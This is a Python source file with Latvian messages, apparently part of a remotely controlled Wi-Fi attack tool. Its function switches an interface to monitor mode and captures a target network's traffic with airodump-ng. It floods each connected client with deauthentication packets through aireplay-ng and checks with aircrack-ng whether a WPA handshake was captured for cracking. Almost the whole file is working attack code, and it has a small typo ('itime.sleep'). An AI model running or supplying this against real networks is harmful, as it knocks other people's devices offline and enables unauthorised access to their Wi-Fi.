import subprocess
import time
import os
import select


def wifi_attack(sock, target_id):
    global discovered_networks
    try:
        idx = int(target_id) - 1
        target = discovered_networks[idx]
        bssid, chan = target['bssid'], target['chan']

        # 1. TOTAL RESET & CLEANUP
        run_cmd("sudo rfkill unblock wifi")
        run_cmd("sudo airmon-ng check kill")
        run_cmd(f"sudo ip link set {HACK_INTERFACE} down")
        run_cmd(f"sudo iw dev {HACK_INTERFACE} set type monitor")
        run_cmd(f"sudo ip link set {HACK_INTERFACE} up")
        run_cmd(f"sudo iw dev {HACK_INTERFACE} set channel {chan}")

        # 2. Atrodam aktīvos klientus (STATIONS)
        sock.sendall(f"[*] Meklēju mērķus pie {target['ssid']}...\n".encode('utf-8'))
        clients = get_clients(bssid, chan, duration=10)

        path = f"/tmp/final_hshake_{bssid.replace(':', '')}"
        run_cmd(f"sudo rm -f {path}*")

        dump_proc = subprocess.Popen(
            f"sudo airodump-ng -c {chan} --bssid {bssid} -w {path} --ignore-negative-one {HACK_INTERFACE}",
            shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )

        # 3. Mērķētais flood uz katru atrasto ierīci
        if clients:
            for client in clients:
                sock.sendall(f"[!] TRIECIENS ierīcei: {client}\n".encode('utf-8'))
                # Sūtām deauth tieši klientam (visefektīvākā metode)
                run_cmd(
                    f"sudo timeout 10 aireplay-ng -0 50 -a {bssid} -c {client} --ignore-negative-one {HACK_INTERFACE}")
        else:
            sock.sendall("[?] Neviena ierīce nav redzama. Sūtu vispārējo flood...\n".encode('utf-8'))
            run_cmd(f"sudo timeout 20 aireplay-ng -0 0 -a {bssid} --ignore-negative-one {HACK_INTERFACE}")

        # 4. Handshake pārbaude
        time.sleep(5)
        cap_file = f"{path}-01.cap"
        itime.sleep(3)
        if os.path.exists(cap_file):
            check_out = run_cmd(f"sudo aircrack-ng {cap_file}")
            if "1 handshake" in check_out:
                dump_proc.terminate()
                return f"[+++] ĪSTS HANDSHAKE NOTVERTS! Fails: {cap_file}".encode('utf-8')
            else:
                dump_proc.terminate()
                return "[-] Fails izveidots, bet handshake tajā nav (0 handshake). Mēģini tuvāk ierīcēm.".encode('utf-8')

    except Exception as e:
        return f"[-] Avārija: {str(e)}".encode('utf-8')